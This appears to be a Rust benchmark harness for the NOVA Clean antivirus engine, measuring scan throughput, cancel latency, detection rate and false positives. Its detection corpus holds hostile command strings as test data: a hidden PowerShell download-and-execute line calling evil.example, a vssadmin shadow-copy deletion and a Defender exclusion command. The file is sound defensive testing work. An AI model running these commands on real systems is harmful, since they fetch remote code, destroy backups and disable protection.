//! NOVA Clean benchmark harness — REAL measured numbers only.
//!
//! Run: `cargo run --release --example bench`
//!
//! Measures, on this machine, with networking conceptually absent (the
//! engine contains no network code at all — asserted by
//! tests/offline_mode.rs):
//!   * scan throughput (files/sec, MB/s), cold and with the scan cache warm
//!   * detection rate on the synthetic detection corpus (target 100%)
//!   * false positives on the clean corpus (target 0 ConfirmedMalware)
//!   * ransomware-simulator behaviour detection, and backup-like non-trigger
//!   * scan cancellation latency
//!
//! All corpora are synthetic and harmless (EICAR test string is the only
//! "malware" fixture, per project policy).

use novaclean_engine::behaviour::{BehaviourEvent, BehaviourMonitor, BehaviourPolicy, EventKind};
use novaclean_engine::scan::{run_scan, CancelToken, ScanMode};
use novaclean_engine::scan_cache::ScanCache;
use novaclean_engine::scanner::{scan_bytes, Verdict};
use novaclean_engine::signatures::SignatureDb;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::time::Instant;

fn bench_dir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("novaclean-bench-{}-{}", tag, std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// Deterministic pseudo-random bytes (xorshift) — compressible-ish mix.
fn prng_bytes(seed: u64, n: usize) -> Vec<u8> {
    let mut s = seed.max(1);
    let mut out = Vec::with_capacity(n);
    for _ in 0..n {
        s ^= s << 13;
        s ^= s >> 7;
        s ^= s << 17;
        out.push((s >> 32) as u8);
    }
    out
}

fn build_throughput_corpus(dir: &Path, files: usize) -> u64 {
    let mut total = 0u64;
    for i in 0..files {
        let kind = i % 4;
        let (name, data) = match kind {
            0 => (
                format!("doc-{i}.txt"),
                format!(
                    "Quarterly report {i}\n{}\n",
                    "lorem ipsum dolor sit amet ".repeat(40)
                )
                .into_bytes(),
            ),
            1 => (format!("data-{i}.bin"), prng_bytes(0x9e37 + i as u64, 8192)),
            2 => (
                format!("log-{i}.log"),
                (0..200)
                    .map(|l| {
                        format!(
                            "2026-11-28T07:{:02}:{:02} INFO worker ok {l}\n",
                            l % 60,
                            l % 60
                        )
                    })
                    .collect::<String>()
                    .into_bytes(),
            ),
            _ => (
                format!("src-{i}.rs"),
                format!(
                    "// module {i}\npub fn f_{i}(x: u32) -> u32 {{ x.wrapping_mul({}) }}\n",
                    31 + i
                )
                .into_bytes(),
            ),
        };
        total += data.len() as u64;
        std::fs::write(dir.join(name), data).unwrap();
    }
    total
}

fn main() {
    let today: u64 = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs()
        / 86_400;
    let db = SignatureDb::builtin();
    println!("== NOVA Clean benchmark (offline — engine has no network code) ==");

    // ---- Throughput -------------------------------------------------------
    let tdir = bench_dir("throughput");
    let total_bytes = build_throughput_corpus(&tdir, 600);
    let cancel = CancelToken::new();
    let t0 = Instant::now();
    let stats = run_scan(
        &ScanMode::Custom(vec![tdir.clone()]),
        &db,
        today,
        None,
        &cancel,
        &|_| {},
    );
    let wall = t0.elapsed().as_secs_f64();
    let files_per_sec = stats.files_scanned as f64 / wall;
    let mb_per_sec = (stats.bytes_scanned as f64 / 1_048_576.0) / wall;
    println!("throughput_cold files={} bytes={} wall_s={:.3} files_per_sec={:.1} mb_per_sec={:.2} corpus_mb={:.2}",
        stats.files_scanned, stats.bytes_scanned, wall, files_per_sec, mb_per_sec, total_bytes as f64 / 1_048_576.0);

    // Warm-cache second pass (clean files skipped by mtime/size/hash key).
    let mut cache = ScanCache::new();
    let cancel2 = CancelToken::new();
    let _ = run_scan(
        &ScanMode::Custom(vec![tdir.clone()]),
        &db,
        today,
        Some(&mut cache),
        &cancel2,
        &|_| {},
    );
    let cancel3 = CancelToken::new();
    let t1 = Instant::now();
    let stats2 = run_scan(
        &ScanMode::Custom(vec![tdir.clone()]),
        &db,
        today,
        Some(&mut cache),
        &cancel3,
        &|_| {},
    );
    let wall2 = t1.elapsed().as_secs_f64();
    println!(
        "throughput_warm_cache files={} skipped_cache={} wall_s={:.3} files_per_sec={:.1}",
        stats2.files_scanned,
        stats2.files_skipped_cache,
        wall2,
        stats2.files_scanned as f64 / wall2.max(0.000_001)
    );

    // ---- Cancel latency ----------------------------------------------------
    // Live cancel: scan a fresh (uncached) copy of the corpus on a thread,
    // cancel from here, measure time from cancel() until run_scan returns.
    let cdir = bench_dir("cancel");
    build_throughput_corpus(&cdir, 600);
    let cancel4 = CancelToken::new();
    let cancel4_thread = cancel4.clone(); // Clone shares the same flag (Arc).
    let db2 = SignatureDb::builtin();
    let handle = std::thread::spawn(move || {
        run_scan(
            &ScanMode::Custom(vec![cdir]),
            &db2,
            today,
            None,
            &cancel4_thread,
            &|_| {},
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(5));
    let tc = Instant::now();
    cancel4.cancel();
    let s4 = handle.join().unwrap();
    let cancel_latency_ms = tc.elapsed().as_secs_f64() * 1000.0;
    println!(
        "cancel_live cancelled={} files_scanned={} latency_ms={:.2}",
        s4.cancelled, s4.files_scanned, cancel_latency_ms
    );
    // Pre-cancelled token: returns before scanning anything.
    let cancel5 = CancelToken::new();
    cancel5.cancel();
    let t2 = Instant::now();
    let s5 = run_scan(
        &ScanMode::Custom(vec![tdir.clone()]),
        &db,
        today,
        None,
        &cancel5,
        &|_| {},
    );
    let cancel_wall_ms = t2.elapsed().as_secs_f64() * 1000.0;
    println!(
        "cancel_pre_cancelled cancelled={} files_scanned={} return_ms={:.2}",
        s5.cancelled, s5.files_scanned, cancel_wall_ms
    );

    // ---- Detection corpus (offline) ---------------------------------------
    let eicar = novaclean_engine::signatures::EICAR_PATTERN.to_vec();
    let mut det_total = 0usize;
    let mut det_hit = 0usize;
    let mut check = |name: &str, bytes: &[u8], fname: &str| {
        det_total += 1;
        let r = scan_bytes(bytes, fname);
        let hit = r.verdict != Verdict::Clean;
        if hit {
            det_hit += 1;
        }
        println!("detect {} verdict={:?} hit={}", name, r.verdict, hit);
    };
    check("eicar-file", &eicar, "eicar.com.txt");
    // EICAR inside a stored ZIP.
    let mut z = Vec::new();
    z.extend_from_slice(&0x04034b50u32.to_le_bytes());
    z.extend_from_slice(&20u16.to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z.extend_from_slice(&novaclean_engine::hash::crc32(&eicar).to_le_bytes());
    z.extend_from_slice(&(eicar.len() as u32).to_le_bytes());
    z.extend_from_slice(&(eicar.len() as u32).to_le_bytes());
    z.extend_from_slice(&13u16.to_le_bytes());
    z.extend_from_slice(&0u16.to_le_bytes());
    z.extend_from_slice(b"eicar.com.txt");
    z.extend_from_slice(&eicar);
    check("eicar-in-zip", &z, "bundle.zip");
    check("dropper-script",
        b"powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\"",
        "drop.ps1");
    check(
        "shadow-deletion-script",
        b"vssadmin delete shadows /all /quiet",
        "clean.ps1",
    );
    check(
        "defender-tamper-script",
        b"Add-MpPreference -ExclusionPath C:\\Temp\\evil",
        "t.ps1",
    );
    println!(
        "offline_detection {}/{} = {:.1}%",
        det_hit,
        det_total,
        100.0 * det_hit as f64 / det_total as f64
    );

    // ---- False-positive corpus ---------------------------------------------
    let clean_items: Vec<(&str, Vec<u8>, &str)> = vec![
        (
            "text-doc",
            b"Meeting notes: buy milk, call the dentist, ship v2 on Friday.".to_vec(),
            "notes.txt",
        ),
        (
            "admin-script",
            b"Get-Service | Where-Object Status -eq Running\nRestart-Service Spooler".to_vec(),
            "admin.ps1",
        ),
        (
            "batch-file",
            b"@echo off\nxcopy /Y src\\* dest\\\necho done".to_vec(),
            "build.bat",
        ),
        (
            "json-data",
            br#"{"name":"nova","version":1,"flags":[true,false]}"#.to_vec(),
            "cfg.json",
        ),
        ("random-binary", prng_bytes(42, 4096), "blob.bin"),
        (
            "source-code",
            b"fn main() { println!(\"hello\"); }".to_vec(),
            "main.rs",
        ),
    ];
    let mut fp = 0usize;
    for (name, bytes, fname) in &clean_items {
        let r = scan_bytes(bytes, fname);
        if r.verdict == Verdict::ConfirmedMalware {
            fp += 1;
        }
        println!(
            "clean {} verdict={:?} score={}",
            name, r.verdict, r.heuristic.score
        );
    }
    println!("false_positives_confirmed {}/{}", fp, clean_items.len());

    // ---- Ransomware behaviour simulation -----------------------------------
    let mut mon = BehaviourMonitor::new(BehaviourPolicy::default());
    let mut incident = None;
    for i in 0..40u64 {
        let ev = BehaviourEvent {
            ts_secs: 1_000 + i / 10,
            process: "evil-sim.exe".into(),
            kind: EventKind::FileModified {
                path: format!("C:\\Docs\\file{i}.docx"),
                high_entropy_content: true,
            },
        };
        if let Some(inc) = mon.observe(ev) {
            incident = Some(inc);
            break;
        }
        let ev2 = BehaviourEvent {
            ts_secs: 1_000 + i / 10,
            process: "evil-sim.exe".into(),
            kind: EventKind::FileRenamed {
                from: format!("C:\\Docs\\file{i}.docx"),
                to: format!("C:\\Docs\\file{i}.docx.locked"),
            },
        };
        if let Some(inc) = mon.observe(ev2) {
            incident = Some(inc);
            break;
        }
    }
    println!(
        "ransomware_sim incident_raised={} score={}",
        incident.is_some(),
        incident.as_ref().map(|i| i.score).unwrap_or(0)
    );

    let mut mon2 = BehaviourMonitor::new(BehaviourPolicy::default());
    let mut benign_incident = false;
    for i in 0..12u64 {
        let ev = BehaviourEvent {
            ts_secs: 2_000 + i * 30,
            process: "explorer.exe".into(),
            kind: EventKind::FileModified {
                path: format!("C:\\Docs\\note{i}.txt"),
                high_entropy_content: false,
            },
        };
        if mon2.observe(ev).is_some() {
            benign_incident = true;
        }
    }
    println!("backup_like_activity incident_raised={}", benign_incident);

    let _ = std::io::stdout().flush();
    let _ = std::fs::remove_dir_all(&tdir);
}
